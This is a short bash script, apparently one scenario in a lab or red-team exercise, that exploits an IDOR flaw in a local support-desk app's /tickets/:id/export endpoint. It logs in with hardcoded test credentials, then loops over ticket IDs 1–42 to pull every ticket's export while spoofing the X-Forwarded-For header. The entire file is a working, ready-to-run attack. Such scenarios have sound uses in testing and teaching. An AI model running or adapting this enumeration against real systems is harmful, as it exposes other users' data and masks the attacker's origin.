#!/usr/bin/env bash
# Scenario 4 : IDOR sur /tickets/:id/export -- MITRE T1213

curl -s -c cookies.txt -X POST http://127.0.0.1:3000/login \
     -d "email=jdupont@supportdesk.local&password=User_123" -o /dev/null


for id in $(seq 1 42)
do
     echo "===== ticket $id ====="
     curl -s -b cookies.txt \
          -H "X-Forwarded-For: 203.0.113.42" \
          "http://127.0.0.1:3000/tickets/$id/export"
     echo
done
